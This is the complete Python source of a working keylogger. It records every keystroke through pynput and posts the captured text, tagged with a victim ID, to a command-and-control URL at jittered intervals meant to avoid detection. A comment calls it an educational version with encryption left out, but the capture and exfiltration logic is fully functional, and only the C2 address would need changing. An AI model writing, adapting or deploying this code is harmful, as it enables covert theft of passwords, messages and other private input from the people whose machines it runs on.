import requests
import time
import random
from pynput import keyboard

# --- Configuration ---
C2_URL = "http://127.0.0.1:5000/report"
BEACON_INTERVAL = 10 # Seconds
JITTER = 3.0 # Max number of seconds to add/subtract from the interval

# --- PLACEHOLDER for encryption. Use a real library like 'cryptography'. ---
def encrypt_data(data):
    """Placeholder function for encrypting data before sending."""
    # In a real scenario, you would use AES or RSA encryption here.
    # For this example, we'll just return it as-is.
    print("(Note: Data is NOT encrypted in this educational version)")
    return data

class Keylogger:
    def __init__(self, interval, jitter):
        self.interval = interval
        self.jitter = jitter
        self.log = ""
        # Track the state of modifier keys
        self.modifier_keys = {
            keyboard.Key.shift, keyboard.Key.shift_r,
            keyboard.Key.ctrl, keyboard.Key.ctrl_r,
            keyboard.Key.alt, keyboard.Key.alt_r
        }
        self.pressed_modifiers = set()

    def on_press(self, key):
        """Records a key press to the log, handling special keys."""
        if key in self.modifier_keys:
            self.pressed_modifiers.add(key)
            return

        key_str = self._key_to_string(key)
        self.log += key_str

    def on_release(self, key):
        """Updates the state of released modifier keys."""
        if key in self.modifier_keys and key in self.pressed_modifiers:
            self.pressed_modifiers.remove(key)

    def _key_to_string(self, key):
        """Converts a key object to a more readable string format."""
        if hasattr(key, 'char') and key.char is not None:
            # If shift is pressed, it's already uppercase.
            return key.char
        elif key == keyboard.Key.space:
            return " "
        elif key == keyboard.Key.enter:
            return "[ENTER]\n"
        elif key == keyboard.Key.backspace:
            # Handle backspace by removing the last character from the log
            if self.log: # Check if the log is not empty
                self.log = self.log[:-1]
            return "[BACKSPACE]" # Log the action itself
        else:
            # Format other special keys
            return f"[{str(key).replace('Key.', '')}]"

    def report_to_c2(self):
        """Encrypts and sends a beacon to the C2 server."""
        if not self.log:
            data_to_send = "[HEARTBEAT]"
        else:
            data_to_send = self.log

        # Encrypt the data before sending
        encrypted_data = encrypt_data(data_to_send)

        payload = {'id': 'victim_pc_1', 'data': encrypted_data}

        try:
            requests.post(C2_URL, json=payload)
            print(f"Beacon sent. Reported: {data_to_send}")
            self.log = "" # Clear log after successful send
        except requests.exceptions.RequestException as e:
            print(f"Could not connect to C2 server: {e}. Caching log.")

    def start(self):
        """Starts the key listener and the main reporting loop."""
        listener = keyboard.Listener(on_press=self.on_press, on_release=self.on_release)
        listener.start()

        print("Keylogger started. Beaconing to C2 server...")
        while True:
            # Add jitter to the beacon interval to avoid predictable patterns
            sleep_time = self.interval + random.uniform(-self.jitter, self.jitter)
            time.sleep(max(1, sleep_time)) # Ensure sleep time is at least 1s
            self.report_to_c2()

if __name__ == "__main__":
    kl = Keylogger(interval=BEACON_INTERVAL, jitter=JITTER)
    kl.start()